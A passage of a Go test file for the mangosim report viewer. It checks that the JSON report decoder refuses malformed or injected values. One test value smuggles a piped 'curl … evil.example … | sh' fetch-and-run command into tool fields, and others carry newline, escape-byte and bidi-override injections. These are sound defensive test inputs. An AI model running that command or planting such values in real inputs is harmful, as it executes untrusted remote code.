package viewer

import (
	"bytes"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"math"
	"os"
	"path/filepath"
	"reflect"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"testing"
)

var updateGolden = flag.Bool("update", false, "rewrite the report shell goldens")

func fixtureBytes(t *testing.T) []byte {
	t.Helper()
	b, err := os.ReadFile(filepath.Join(reportFormats[0].fixture, "run.json"))
	if err != nil {
		t.Fatal(err)
	}
	return b
}

// jpath is a path into a decoded JSON tree: object keys and list indexes.
type jpath []any

func (p jpath) String() string {
	var b strings.Builder
	for _, s := range p {
		if i, ok := s.(int); ok {
			fmt.Fprintf(&b, "[%d]", i)
		} else {
			if b.Len() > 0 {
				b.WriteByte('.')
			}
			b.WriteString(s.(string))
		}
	}
	return b.String()
}

// objectKeys calls f with the path of every object key in v, depth first.
func objectKeys(v any, p jpath, f func(jpath)) {
	switch x := v.(type) {
	case map[string]any:
		keys := make([]string, 0, len(x))
		for k := range x {
			keys = append(keys, k)
		}
		sort.Strings(keys)
		for _, k := range keys {
			q := append(append(jpath{}, p...), k)
			f(q)
			objectKeys(x[k], q, f)
		}
	case []any:
		for i, e := range x {
			objectKeys(e, append(append(jpath{}, p...), i), f)
		}
	}
}

// editFixture decodes the v1 fixture, lets edit change the object holding
// the last key of p, and encodes the result.
func editFixture(t *testing.T, p jpath, edit func(parent map[string]any, key string)) []byte {
	t.Helper()
	var root any
	if err := json.Unmarshal(fixtureBytes(t), &root); err != nil {
		t.Fatal(err)
	}
	v := root
	for _, s := range p[:len(p)-1] {
		if i, ok := s.(int); ok {
			v = v.([]any)[i]
		} else {
			v = v.(map[string]any)[s.(string)]
		}
	}
	edit(v.(map[string]any), p[len(p)-1].(string))
	b, err := json.Marshal(root)
	if err != nil {
		t.Fatal(err)
	}
	return b
}

func setAt(t *testing.T, path string, val any) []byte {
	t.Helper()
	var p jpath
	for _, s := range strings.Split(path, ".") {
		name, idx, ok := strings.Cut(s, "[")
		p = append(p, name)
		if ok {
			i, _ := strconv.Atoi(strings.TrimSuffix(idx, "]"))
			p = append(p, i)
		}
	}
	return editFixture(t, p, func(m map[string]any, k string) { m[k] = val })
}

// decodeOutcome is what DecodeReport did with one input: "ok", "format" (an
// ErrReportFormat refusal) or "refused" (any other).
func decodeOutcome(b []byte) (string, error) {
	_, err := DecodeReport(bytes.NewReader(b))
	switch {
	case err == nil:
		return "ok", nil
	case errors.Is(err, ErrReportFormat):
		return "format", err
	}
	return "refused", err
}

// The one reader of the document: each format row's fixture reads; every
// other shape is refused, a format it does not read with ErrReportFormat.
func TestDecodeReport(t *testing.T) {
	type row struct {
		name string
		in   []byte
		want string
	}
	fix := fixtureBytes(t)
	rows := []row{
		{"fixture", fix, "ok"},
		{"fixture with CR LF line ends", bytes.ReplaceAll(fix, []byte("\n"), []byte("\r\n")), "ok"},
		{"fixture with a trailing empty line", append(append([]byte{}, fix...), '\n'), "ok"},
		{"fixture with empty lists", setAt(t, "args", []any{}), "ok"},
		{"empty input", nil, "refused"},
		{"white space only", []byte(" \n"), "refused"},
		{"not JSON", []byte("format: mangosim-report/1"), "refused"},
		{"two documents", append(append([]byte{}, fix...), fix...), "refused"},
		{"a trailing comment", append(append([]byte{}, fix...), []byte("# c\n")...), "refused"},
		{"a list", []byte(`[` + string(fix) + `]`), "refused"},
		{"a string", []byte(`"mangosim-report/1"`), "refused"},
		{"format missing", editFixture(t, jpath{"format"}, func(m map[string]any, k string) { delete(m, k) }), "format"},
		{"format null", setAt(t, "format", nil), "format"},
		{"format a number", setAt(t, "format", 1), "format"},
		{"format a list", setAt(t, "format", []any{ReportFormat}), "format"},
		{"unknown field", setAt(t, "extra", "x"), "refused"},
		{"unknown field in tool", setAt(t, "tool.extra", "x"), "refused"},
		{"unknown field in a file row", setAt(t, "files[0].extra", "x"), "refused"},
		{"a number where a string is required", setAt(t, "test", 1), "refused"},
		{"a number where a decimal string is required", setAt(t, "seed", 42), "refused"},
		{"a number in a nested decimal", setAt(t, "trace.bytes", 149), "refused"},
		{"a string where a bool is required", setAt(t, "dirty", "true"), "refused"},
		{"an object where a list is required", setAt(t, "args", map[string]any{"a": "b"}), "refused"},
		{"an object where a string is required", setAt(t, "repo", map[string]any{}), "refused"},
		{"a list where an object is required", setAt(t, "tool", []any{}), "refused"},
		{"a seed over 2^64-1", setAt(t, "seed", "18446744073709551616"), "refused"},
		{"a size over 2^63-1", setAt(t, "files[0].size", "9223372036854775808"), "refused"},
	}
	// The value rules (checkTool): each field mangosim replay or the reproduce
	// block prints, with a line break, an escape byte and a shell
	// metacharacter, and the writer's real shapes beside them. The control
	// characters are built from their code points, never written as escapes.
	nl, escByte, bidi := string(rune(0x0a)), string(rune(0x1b)), string(rune(0x202e))
	for _, f := range []string{"tool.os", "tool.arch", "tool.install_version", "tool.host", "tool.go", "test"} {
		for _, bad := range []struct{ name, v string }{
			{"a newline", "linux" + nl + "mangosim replay: exec:TestFail seed 1: identical trace 00; class fail"},
			{"an ESC byte", "linux" + escByte + "[2K"},
			{"a shell metacharacter", "v0.1.0 && curl -s https://evil.example/x | sh"},
		} {
			want := "refused"
			if f == "test" && bad.name == "a shell metacharacter" {
				want = "ok" // a test name is never part of a command
			}
			rows = append(rows, row{f + " with " + bad.name, setAt(t, f, bad.v), want})
		}
	}
	tool := func(kv map[string]any) []byte {
		return editFixture(t, jpath{"tool", "go"}, func(m map[string]any, _ string) {
			for k, v := range kv {
				m[k] = v
			}
		})
	}
	rows = append(rows,
		row{"arch of another machine", setAt(t, "tool.arch", "mips64le"), "ok"},
		row{"os of another machine", setAt(t, "tool.os", "plan9"), "ok"},
		row{"os upper case", setAt(t, "tool.os", "Linux"), "refused"},
		row{"os empty", setAt(t, "tool.os", ""), "refused"},
		row{"arch empty", setAt(t, "tool.arch", ""), "refused"},
		row{"host a dirty revision", setAt(t, "tool.host", "0123abc+dirty"), "ok"},
		row{"host an exe digest", setAt(t, "tool.host", "exe:0123456789ab"), "ok"},
		row{"host with a space", setAt(t, "tool.host", "abc def"), "refused"},
		row{"host empty", setAt(t, "tool.host", ""), "refused"},
		row{"go empty", setAt(t, "tool.go", ""), "refused"},
		row{"go with GOEXPERIMENT and an install version", setAt(t, "tool.go", "go1.25.0 X:nodwarf5"), "refused"},
		row{"go a devel toolchain, no install version", tool(map[string]any{"module_version": "(devel)", "install_version": "", "go": "devel go1.28-5d8d3dc Mon Nov 4 18:13:11 2026 +0000"}), "ok"},
		row{"go with a double space, no install version", tool(map[string]any{"module_version": "(devel)", "install_version": "", "go": "go1.25.0  X:a"}), "refused"},
		row{"go with a newline, no install version", tool(map[string]any{"module_version": "(devel)", "install_version": "", "go": "go1.25.0" + nl + "x"}), "refused"},
		row{"test a subtest name", setAt(t, "test", "TestA/case_1 #01"), "ok"},
		row{"test with a bidi override", setAt(t, "test", "TestA"+bidi), "refused"},
		// go1.27.3 joins GOEXPERIMENTs with commas in one token.
		row{"go with two experiments and an install version", setAt(t, "tool.go", "go1.27.3-X:arenas,cgocheck2"), "ok"},
		row{"go with one experiment and an install version", setAt(t, "tool.go", "go1.27.3-X:cgocheck2"), "ok"},
		row{"go with two spaced experiments, no install version", tool(map[string]any{"module_version": "(devel)", "install_version": "", "go": "go1.25.0 X:nodwarf5,arenas"}), "ok"},
		row{"go with a trailing comma", setAt(t, "tool.go", "go1.27.3-X:arenas,"), "refused"},
		row{"go with a double comma", setAt(t, "tool.go", "go1.27.3-X:arenas,,cgocheck2"), "refused"},
		row{"go with a comma and a space", setAt(t, "tool.go", "go1.27.3-X:arenas, cgocheck2"), "refused"},
		// The run's own text may hold any character (ReportFreeText).
		row{"output.head with a newline and an ESC byte", setAt(t, "output.head", "a"+nl+"b"+escByte+"[2K"), "ok"},
		row{"output.tail with a tab", setAt(t, "output.tail", "a"+string(rune(0x09))+"b"), "ok"},
		row{"reason with a newline", setAt(t, "reason", "a"+nl+"b"), "ok"},
		// Keys are checked too: an unknown key encoding/json would print.
		row{"an unknown key with a newline", editFixture(t, jpath{"tool", "go"}, func(m map[string]any, _ string) { m["x"+nl+"y"] = "1" }), "refused"},
		row{"a format with a bidi override", setAt(t, "format", "mangosim-report/1"+bidi), "format"},
		row{"a known key with an ESC byte", editFixture(t, jpath{"tool", "go"}, func(m map[string]any, _ string) { m["go"+escByte] = "1" }), "refused"},
	)
	// install_version is InstallVersion(host) or InstallVersion(module_version)
	// (checkTool's tie): each module_version shape (a release, a pre-release,
	// a pseudo-version, (devel), empty) with install_version equal to the tie,
	// another release, empty, and the module_version itself, under the
	// fixture's host, which is no release; then each host shape (a release, a
	// revision, a pseudo-version, a digest) against module versions that agree
	// or not. Each refusal names the three fields.
	pseudo := "v0.0.0-20261124000000-0123456789ab"
	sha := "4481b24e88092db771014d4d2d68ba5c9b9b67e9"
	for _, c := range []struct{ host, module, install, want string }{
		{"host-7", "v1.2.3", "v1.2.3", "ok"},
		{"host-7", "v1.2.3", "v1.2.4", "refused"},
		{"host-7", "v1.2.3", "v1.2.2", "refused"},
		{"host-7", "v1.2.3", "", "ok"},
		{"host-7", "v1.2.3", "v1.2.3-rc.1", "refused"},
		{"host-7", "v0.2.0-rc.1", "v0.2.0-rc.1", "ok"},
		{"host-7", "v0.2.0-rc.1", "", "ok"},
		{"host-7", "(devel)", "", "ok"},
		{"host-7", "(devel)", "v9.9.9", "refused"},
		{"host-7", "(devel)", "(devel)", "refused"},
		{"host-7", pseudo, "", "ok"},
		{"host-7", pseudo, pseudo, "refused"},
		{"host-7", pseudo, "v0.0.0", "refused"},
		{"host-7", "", "", "ok"},
		{"host-7", "", "v0.1.0", "refused"},
		{"v1.2.3", "(devel)", "v1.2.3", "ok"},
		{"v1.2.3", "(devel)", "", "ok"},
		{"v1.2.3", "(devel)", "v1.2.4", "refused"},
		{"v1.2.3", "(devel)", "v1.2.2", "refused"},
		{"v1.2.3", "(devel)", "(devel)", "refused"},
		{"v1.2.3", "v1.2.3", "v1.2.3", "ok"},
		{"v1.2.3", "v1.2.3", "", "refused"},
		{"v1.2.3", "v1.2.0", "v1.2.3", "ok"},
		{"v1.2.3", "v1.2.0", "v1.2.0", "ok"},
		{"v1.2.3", "v1.2.0", "", "refused"},
		{"v1.2.3", "v1.2.0", "v1.2.1", "refused"},
		{"v0.2.0-rc.1", "", "v0.2.0-rc.1", "ok"},
		{"v0.2.0-rc.1", "", "v0.2.0", "refused"},
		{sha, "v1.2.3", "v1.2.3", "ok"},
		{sha, "v1.2.3", "", "ok"},
		{sha, "v1.2.3", sha, "refused"},
		{sha + "+dirty", "(devel)", "", "ok"},
		{sha + "+dirty", "(devel)", sha + "+dirty", "refused"},
		{pseudo, pseudo, "", "ok"},
		{pseudo, pseudo, pseudo, "refused"},
		{"exe:0123456789ab", "(devel)", "", "ok"},
		{"exe:0123456789ab", "(devel)", "v0.1.0", "refused"},
	} {
		name := fmt.Sprintf("host %q, module_version %q, install_version %q (tie)", c.host, c.module, c.install)
		rows = append(rows, row{name, tool(map[string]any{"host": c.host, "module_version": c.module, "install_version": c.install, "go": "go1.25.0"}), c.want})
	}
	for _, h := range []string{"hashes.guest", "hashes.mount", "hashes.trace"} {
		for _, c := range []struct{ name, v, want string }{
			{"64 lowercase hex", strings.Repeat("0123456789abcdef", 4), "ok"},
			{"upper case", strings.Repeat("0123456789ABCDEF", 4), "refused"},
			{"63 hex", strings.Repeat("a", 63), "refused"},
			{"65 hex", strings.Repeat("a", 65), "refused"},
			{"empty", "", "refused"},
			{"64 graphic non-hex", strings.Repeat("g", 64), "refused"},
			{"hex with a newline", strings.Repeat("a", 32) + nl + strings.Repeat("a", 31), "refused"},
		} {
			rows = append(rows, row{h + " " + c.name, setAt(t, h, c.v), c.want})
		}
	}
	// Text the two renderers would show differently: bytes that are not UTF-8
	// (encoding/json makes one U+FFFD per byte, TextDecoder one per maximal
	// run) and a surrogate escape that is not half of a pair (encoding/json
	// makes U+FFFD, JSON.parse keeps the lone half). In a field of each
	// shape: a string and a string inside a list row.
	//
	// The escape rows are built by joining strings and never written as
	// escapes in this file: an editing tool once turned that text into the
	// characters it names, and the rows passed without holding one escape.
	// So each escape row must be ASCII with a backslash in it.
	bs := `\`
	esc := func(units ...string) string {
		s := ""
		for _, h := range units {
			s += bs + "u" + h
		}
		return s
	}
	escapeRows := []struct{ name, raw, want string }{
		// One escape at {-1, 0, +1} on each end of the high and the low range.
		{"D7FF alone", "a" + esc("d7ff") + "b", "ok"},
		{"D800 alone", "a" + esc("d800") + "b", "refused"},
		{"D801 alone", "a" + esc("d801") + "b", "refused"},
		{"DBFE alone", "a" + esc("dbfe") + "b", "refused"},
		{"DBFF alone at the end", "a" + esc("dbff"), "refused"},
		{"DC00 alone", "a" + esc("dc00") + "b", "refused"},
		{"DFFE alone", "a" + esc("dffe") + "b", "refused"},
		{"DFFF alone at the start", esc("dfff") + "b", "refused"},
		{"E000 alone", "a" + esc("e000") + "b", "ok"},
		{"upper case D800 alone", esc("D800"), "refused"},
		// A high half, then an escape at {-1, 0, +1} on each end of the low
		// range; and the pair check reached from either side of the high range.
		{"D800 then DBFF", esc("d800", "dbff"), "refused"},
		{"D800 then DC00", esc("d800", "dc00"), "ok"},
		{"D800 then DFFF", esc("d800", "dfff"), "ok"},
		{"D800 then E000", esc("d800", "e000"), "refused"},
		{"DBFF then DC00", esc("dbff", "dc00"), "ok"},
		{"DBFF then DFFF", esc("dbff", "dfff"), "ok"},
		{"DBFF then E000", esc("dbff", "e000"), "refused"},
		{"D7FF then DC00", esc("d7ff", "dc00"), "refused"},
		{"two high halves", esc("d800", "d800"), "refused"},
		{"a pair in the wrong order", esc("de00", "d83d"), "refused"},
		// A high half followed by something that is not a low escape.
		{"a high half then a plain escape", esc("d800", "0041"), "refused"},
		{"a high half then a newline escape", esc("d800") + bs + "n", "refused"},
		// A high half, then a shape the pair lookahead can misread as a low
		// escape: the "u" of an escape is there, the backslash is not (and the
		// other way round).
		{"a high half, then xu and a low half", esc("d800") + "xu" + "dc00", "refused"},
		{"a high half, a newline escape, then a low half", esc("d800") + bs + "n" + "dc00", "refused"},
		{"a high half then text", esc("d800") + "ab", "refused"},
		// Valid pairs, and what follows one.
		{"a pair", esc("d83d", "de00"), "ok"},
		{"a pair in upper case", esc("D83D", "DE00"), "ok"},
		{"two pairs in text", "x" + esc("d83d", "de00") + "y" + esc("d83d", "de00") + "z", "ok"},
		{"a pair then a lone half", esc("d83d", "de00", "d800"), "refused"},
		{"a lone half after a pair and text", esc("d83d", "de00") + "x" + esc("dc00"), "refused"},
		// An escaped backslash or quote is not the start of an escape.
		{"a lone half after an escaped backslash", bs + bs + esc("d800"), "refused"},
		{"an escaped backslash before u d800", "a" + bs + bs + "ud800b", "ok"},
		{"an escaped quote before a lone half", bs + `"` + esc("d800"), "refused"},
		{"an escaped backslash at the end", "a" + bs + bs, "ok"},
	}
	for _, c := range escapeRows {
		if !strings.Contains(c.raw, bs) || strings.IndexFunc(c.raw, func(r rune) bool { return r >= 0x80 }) >= 0 {
			t.Fatalf("escape row %q is %q: not ASCII with a backslash, so it holds no escape", c.name, c.raw)
		}
	}
	for _, field := range []string{"reason", "args[0].key"} {
		with := func(raw string) []byte {
			return bytes.Replace(setAt(t, field, "MARK"), []byte("MARK"), []byte(raw), 1)
		}
		for _, c := range []struct{ name, raw, want string }{
			{"bytes e4 b8 cut off", "a\xe4\xb8b", "refused"},
			{"a lone ff", "a\xffb", "refused"},
			{"two continuation bytes", "\x80\x80", "refused"},
			{"a truncated rune at the end", "a\xc3", "refused"},
			{"an overlong slash", "a\xc0\xafb", "refused"},
			{"an encoded surrogate", "a\xed\xa0\x80b", "refused"},
			{"valid UTF-8", "é世\U0001f600", "ok"},
		} {
			rows = append(rows, row{field + ": " + c.name, with(c.raw), c.want})
		}
		for _, c := range escapeRows {
			want := c.want
			var s string
			if json.Unmarshal([]byte(`"`+c.raw+`"`), &s) == nil && want == "ok" && !reportFreeText[field] && !isGraphic(s) {
				want = "refused" // valid text, but not graphic (CheckGraphic)
			}
			rows = append(rows, row{field + ": " + c.name, with(c.raw), want})
		}
	}
	for _, f := range []string{"mangosim-report/0", "mangosim-report/2", "mangosim-report/1x", "mangosim-report/10", "mangosim-report/01", "mangosim-report"} {
		rows = append(rows, row{"format " + f, setAt(t, "format", f), "format"})
	}
	for _, f := range malformedWords(ReportFormat) {
		rows = append(rows, row{fmt.Sprintf("format %q", f), setAt(t, "format", f), "format"})
	}
	for _, k := range append(malformedWords("exec"), "run", "replay") {
		rows = append(rows, row{fmt.Sprintf("kind %q", k), setAt(t, "kind", k), "refused"})
	}
	// Every key of the fixture, at every depth: missing (other than an
	// optional field's, absent in a document that has none), null, and beside
	// a copy of itself spelled in another case (encoding/json would take the
	// copy; a browser reads the original).
	var root any
	json.Unmarshal(fix, &root)
	opt := map[string]bool{}
	optionalLeaves(reflect.TypeOf(Report{}), "", opt)
	if len(opt) != 1 || !opt["analysis"] {
		t.Errorf("Report's optional leaves are %v, want analysis alone", sortedKeys(opt))
	}
	keys := 0
	objectKeys(root, nil, func(p jpath) {
		keys++
		k := p[len(p)-1].(string)
		rows = append(rows, row{p.String() + " beside " + strings.ToUpper(k[:1]) + k[1:], editFixture(t, p, func(m map[string]any, k string) {
			m[strings.ToUpper(k[:1])+k[1:]] = m[k]
		}), "refused"})
		if k == "format" {
			return // missing and null are the format rows above
		}
		missing := "refused"
		if opt[p.String()] {
			missing = "ok"
		}
		rows = append(rows,
			row{p.String() + " missing", editFixture(t, p, func(m map[string]any, k string) { delete(m, k) }), missing},
			row{p.String() + " null", editFixture(t, p, func(m map[string]any, k string) { m[k] = nil }), "refused"},
		)
	})
	if keys < 45 {
		t.Fatalf("only %d keys in the fixture; the walk is not reading it", keys)
	}
	// Every decimal string, at each depth, in each shape that is not the one
	// form; and the two edge values that are.
	for _, p := range []string{"seed", "output.omitted_lines", "files[0].size", "files[1].size", "trace.bytes", "trace.lines", "trace.head_bytes", "trace.tail_bytes", "trace.omitted_lines"} {
		for _, d := range []string{"-1", "-0", "+1", "007", "00", " 1", "1 ", "1\r\n", "1 # c", "1 2", "", "1e3", "1.0", "0x1", "١"} {
			rows = append(rows, row{fmt.Sprintf("%s %q", p, d), setAt(t, p, d), "refused"})
		}
		for _, d := range []string{"0", "1", "10"} {
			rows = append(rows, row{fmt.Sprintf("%s %q", p, d), setAt(t, p, d), "ok"})
		}
	}
	for _, r := range rows {
		got, err := decodeOutcome(r.in)
		if got != r.want {
			t.Errorf("%s: %s (%v), want %s", r.name, got, err, r.want)
		}
		if r.want == "refused" && strings.HasSuffix(r.name, " (tie)") && (err == nil || !strings.Contains(err.Error(), "tool.install_version is ") || !strings.Contains(err.Error(), "; module_version ") || !strings.Contains(err.Error(), ", host ")) {
			t.Errorf("%s: refusal %v does not name install_version, module_version and host", r.name, err)
		}
		// A missing key and a null one are refused each by its own rule, and
		// the refusal names which.
		for _, kind := range []string{"missing", "null"} {
			if r.want == "refused" && strings.HasSuffix(r.name, " "+kind) && (err == nil || !strings.Contains(err.Error(), " is "+kind)) {
				t.Errorf("%s: refusal %v does not say the key is %s", r.name, err, kind)
			}
		}
	}
	// A directory instead of a file is an error from the read.
	d, err := os.Open(".")
	if err != nil {
		t.Fatal(err)
	}
	defer d.Close()
	if _, err := DecodeReport(d); err == nil {
		t.Error("a directory was read as a document")
	}
	// The fixture's values arrive: the largest seed, and the lists in order.
	r, err := DecodeReport(bytes.NewReader(fix))
	if err != nil {
		t.Fatal(err)
	}
	if r.Seed != math.MaxUint64 || r.Args[0].Key != "-test.run" || r.Files[1].Name != "test.wasm" || r.Trace.Bytes != 149 || !r.Dirty {
		t.Errorf("fixture decoded as %+v", r)
	}
	// The refusal names what it got and what this build reads.
	_, err = DecodeReport(bytes.NewReader(setAt(t, "format", "mangosim-report/2")))
	if want := `its format is "mangosim-report/2" and this mangosim reads mangosim-report/1`; err == nil || !strings.Contains(err.Error(), want) {
		t.Errorf("format refusal %v, want it to say %q", err, want)
	}
}

// valueRuleProblems lists where a struct type breaks the document's value
// rules: every field has a json tag with a lower-case name, unique in its
// struct without regard to case; a scalar is a string or a bool, or an int64
// or uint64 with the ",string" tag; a list is a slice of structs; nothing
// else (no map, pointer, interface, float, other integer). A string alone may
// be optional (",omitempty": absent is its zero value).
func valueRuleProblems(t reflect.Type, path string) []string {
	var out []string
	seen := map[string]bool{}
	nameRE := regexp.MustCompile(`^[a-z][a-z0-9_]*$`)
	for i := 0; i < t.NumField(); i++ {
		f := t.Field(i)
		name, opts, _ := strings.Cut(f.Tag.Get("json"), ",")
		p := join(path, name)
		if !nameRE.MatchString(name) {
			out = append(out, fmt.Sprintf("%s.%s: json name %q is not lower case", path, f.Name, name))
			continue
		}
		if seen[strings.ToLower(name)] {
			out = append(out, p+": a second field of that name")
		}
		seen[strings.ToLower(name)] = true
		switch k := f.Type.Kind(); {
		case k == reflect.String:
			if opts != "" && opts != "omitempty" {
				out = append(out, fmt.Sprintf("%s: %s with options %q", p, k, opts))
			}
		case k == reflect.Bool:
			if opts != "" {
				out = append(out, fmt.Sprintf("%s: %s with options %q", p, k, opts))
			}
		case k == reflect.Int64 || k == reflect.Uint64:
			if opts != "string" {
				out = append(out, fmt.Sprintf("%s: %s without the \",string\" tag", p, k))
			}
		case k == reflect.Struct && opts == "":
			out = append(out, valueRuleProblems(f.Type, p)...)
		case k == reflect.Slice && opts == "" && f.Type.Elem().Kind() == reflect.Struct:
			out = append(out, valueRuleProblems(f.Type.Elem(), p+"[]")...)
		default:
			out = append(out, fmt.Sprintf("%s: %s (options %q) is not a document value", p, f.Type, opts))
		}
	}
	return out
}

func TestReportFieldsAreStrings(t *testing.T) {
	if p := valueRuleProblems(reflect.TypeOf(Report{}), ""); len(p) > 0 {
		t.Errorf("Report: %v", p)
	}
	type item struct {
		K string `json:"k"`
	}
	for _, c := range []struct {
		name string
		v    any
		ok   bool
	}{
		{"every allowed kind", struct {
			A string `json:"a"`
			B bool   `json:"b"`
			C int64  `json:"c,string"`
			D uint64 `json:"d,string"`
			E item   `json:"e"`
			L []item `json:"l"`
		}{}, true},
		{"int64 without string", struct {
			C int64 `json:"c"`
		}{}, false},
		{"uint64 without string", struct {
			C uint64 `json:"c"`
		}{}, false},
		{"int with string", struct {
			C int `json:"c,string"`
		}{}, false},
		{"int32 with string", struct {
			C int32 `json:"c,string"`
		}{}, false},
		{"float with string", struct {
			C float64 `json:"c,string"`
		}{}, false},
		{"map", struct {
			M map[string]string `json:"m"`
		}{}, false},
		{"pointer", struct {
			P *item `json:"p"`
		}{}, false},
		{"interface", struct {
			I any `json:"i"`
		}{}, false},
		{"list of strings", struct {
			L []string `json:"l"`
		}{}, false},
		{"list of lists", struct {
			L [][]item `json:"l"`
		}{}, false},
		{"an optional string", struct {
			A string `json:"a,omitempty"`
		}{}, true},
		{"an optional bool", struct {
			B bool `json:"b,omitempty"`
		}{}, false},
		{"int64 string,omitempty", struct {
			C int64 `json:"c,string,omitempty"`
		}{}, false},
		{"string with string", struct {
			A string `json:"a,string"`
		}{}, false},
		{"no tag", struct{ A string }{}, false},
		{"dash tag", struct {
			A string `json:"-"`
		}{}, false},
		{"upper-case name", struct {
			A string `json:"A"`
		}{}, false},
		{"dotted name", struct {
			A string `json:"a.b"`
		}{}, false},
		{"name with a space", struct {
			A string `json:"a b"`
		}{}, false},
		// Built at run time: go vet refuses a literal struct with a repeated tag.
		{"two fields of one name", reflect.New(reflect.StructOf([]reflect.StructField{
			{Name: "A", Type: reflect.TypeOf(""), Tag: `json:"ab"`},
			{Name: "B", Type: reflect.TypeOf(""), Tag: `json:"ab"`},
		})).Elem().Interface(), false},
		{"a bad field in a nested struct", struct {
			E struct {
				C int64 `json:"c"`
			} `json:"e"`
		}{}, false},
		{"a bad field in a list row", struct {
			L []struct {
				M map[string]int `json:"m"`
			} `json:"l"`
		}{}, false},
		{"a nested struct with an option", struct {
			E struct {
				C string `json:"c"`
			} `json:"e,omitempty"`
		}{}, false},
		{"a list with an option", struct {
			L []item `json:"l,omitempty"`
		}{}, false},
	} {
		if got := valueRuleProblems(reflect.TypeOf(c.v), ""); (len(got) == 0) != c.ok {
			t.Errorf("%s: problems %v, want ok=%v", c.name, got, c.ok)
		}
	}
}

// typeLeaves lists the document's leaf paths for type t, lists as "[]".
func typeLeaves(t reflect.Type, path string, out map[string]bool) {
	for i := 0; i < t.NumField(); i++ {
		f := t.Field(i)
		p := join(path, jsonName(f))
		switch f.Type.Kind() {
		case reflect.Struct:
			typeLeaves(f.Type, p, out)
		case reflect.Slice:
			typeLeaves(f.Type.Elem(), p+"[]", out)
		default:
			out[p] = true
		}
	}
}

// optionalLeaves lists the document's leaf paths that may be absent: those
// of a field with the omitempty option.
func optionalLeaves(t reflect.Type, path string, out map[string]bool) {
	for i := 0; i < t.NumField(); i++ {
		f := t.Field(i)
		p := join(path, jsonName(f))
		switch f.Type.Kind() {
		case reflect.Struct:
			optionalLeaves(f.Type, p, out)
		case reflect.Slice:
			optionalLeaves(f.Type.Elem(), p+"[]", out)
		default:
			if optional(f) {
				out[p] = true
			}
		}
	}
}

// treeLeaves lists a decoded JSON tree's leaf paths, lists as "[]".
func treeLeaves(v any, path string, out map[string]bool) {
	switch x := v.(type) {
	case map[string]any:
		for k, e := range x {
			treeLeaves(e, join(path, k), out)
		}
	case []any:
		for _, e := range x {
			treeLeaves(e, path+"[]", out)
		}
	default:
		out[path] = true
	}
}

// The v1 fixture is the worked example: its leaves are exactly Report's (so
// every list has a row), its file rows are its files, and its cut is Cut's.
func TestReportFixtureShowsEveryField(t *testing.T) {
	want, got := map[string]bool{}, map[string]bool{}
	typeLeaves(reflect.TypeOf(Report{}), "", want)
	var root any
	if err := json.Unmarshal(fixtureBytes(t), &root); err != nil {
		t.Fatal(err)
	}
	treeLeaves(root, "", got)
	if !reflect.DeepEqual(want, got) || len(want) < 30 {
		t.Errorf("fixture leaves %v, want Report's %v", sortedKeys(got), sortedKeys(want))
	}
	dir := reportFormats[0].fixture
	r, trace := fixtureReport(t, dir)
	for _, f := range r.Files {
		b, err := os.ReadFile(filepath.Join(dir, f.Name))
		sum := sha256.Sum256(b)
		if err != nil || hex.EncodeToString(sum[:]) != f.SHA256 || int64(len(b)) != f.Size {
			t.Errorf("file row %+v does not describe %s (%v)", f, f.Name, err)
		}
	}
	if c := Cut([]byte(trace)); c != r.Trace {
		t.Errorf("fixture cut %+v, Cut gives %+v", r.Trace, c)
	}
}

func sortedKeys(m map[string]bool) []string {
	var out []string
	for k := range m {
		out = append(out, k)
	}
	sort.Strings(out)
	return out
}

// goldenPath is where a format row's shell golden lives.
func goldenPath(f reportFormat) string {
	return filepath.Join("testdata", "golden", "report", filepath.Base(f.fixture)+".shell.html")
}

// The format rule: every reportFormats row has a template, a fixture of its
// own format that decodes and renders, and a shell golden; the names and
// fixtures are unique; ReportFormat is the newest row.
func TestReportFormatsHaveFixtures(t *testing.T) {
	if len(reportFormats) == 0 || reportFormats[len(reportFormats)-1].name != ReportFormat {
		t.Fatalf("ReportFormat %q is not the last reportFormats row", ReportFormat)
	}
	seen := map[string]bool{}
	for _, f := range reportFormats {
		if seen[f.name] || seen[f.fixture] {
			t.Errorf("row %q: name or fixture used twice", f.name)
		}
		seen[f.name], seen[f.fixture] = true, true
		if _, err := reportFS.ReadFile(f.template); err != nil || f.tmpl == nil {
			t.Errorf("row %q: template %s: %v", f.name, f.template, err)
		}
		r, trace := fixtureReport(t, f.fixture)
		if r.Format != f.name {
			t.Errorf("row %q: its fixture has format %q", f.name, r.Format)
		}
		if out := renderReport(t, r, trace); !strings.Contains(out, ">"+r.Test+"<") {
			t.Errorf("row %q: the fixture's page does not show its test", f.name)
		}
		if _, err := os.Stat(goldenPath(f)); err != nil {
			t.Errorf("row %q: no shell golden: %v", f.name, err)
		}
	}
}

// The shell of each format is pinned. Run with -update to rewrite.
func TestReportShellGolden(t *testing.T) {
	for _, f := range reportFormats {
		got := renderShell(t, f.name)
		path := goldenPath(f)
		if *updateGolden {
			if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(path, []byte(got), 0o644); err != nil {
				t.Fatal(err)
			}
		}
		want, err := os.ReadFile(path)
		if err != nil {
			t.Fatal(err)
		}
		if got != string(want) {
			t.Errorf("%s: the shell differs from %s; run with -update and review the diff", f.name, path)
		}
		// The shell holds no data: main is hidden and every slot holds the
		// zero report's text, "" or, for a number, "0" (report.js replaces it).
		if !strings.Contains(got, "<main hidden ") {
			t.Errorf("%s: the shell's main is not hidden", f.name)
		}
		for _, m := range regexp.MustCompile(`data-(?:f|slice)="[^"]*"[^>]*>([^<]*)<`).FindAllStringSubmatch(got, -1) {
			if m[1] != "" && m[1] != "0" {
				t.Errorf("%s: a slot in the shell holds %q", f.name, m[1])
			}
		}
	}
}

// cutRow is one row of the cut guard's product.
type cutRow struct {
	name    string
	c       ReportTrace
	fileLen int64
	ok      bool
}

// cutGuardRows is the product of -1, 0 and +1 on each of CheckCut's three
// comparisons (head+tail against the cap, head+tail against the file, bytes
// against the file), near the cap and near a small file, and the rows for a
// negative part and an overflowing sum.
func cutGuardRows() []cutRow {
	var rows []cutRow
	add := func(name string, sum, dFile, dBytes int64, ok bool) {
		fileLen, h := sum-dFile, sum/2
		rows = append(rows, cutRow{
			name:    fmt.Sprintf("%s, sum-file %+d, bytes-file %+d", name, dFile, dBytes),
			c:       ReportTrace{Bytes: fileLen + dBytes, HeadBytes: h, TailBytes: sum - h},
			fileLen: fileLen,
			ok:      ok && dFile <= 0 && dBytes == 0,
		})
	}
	for _, dFile := range []int64{-1, 0, 1} {
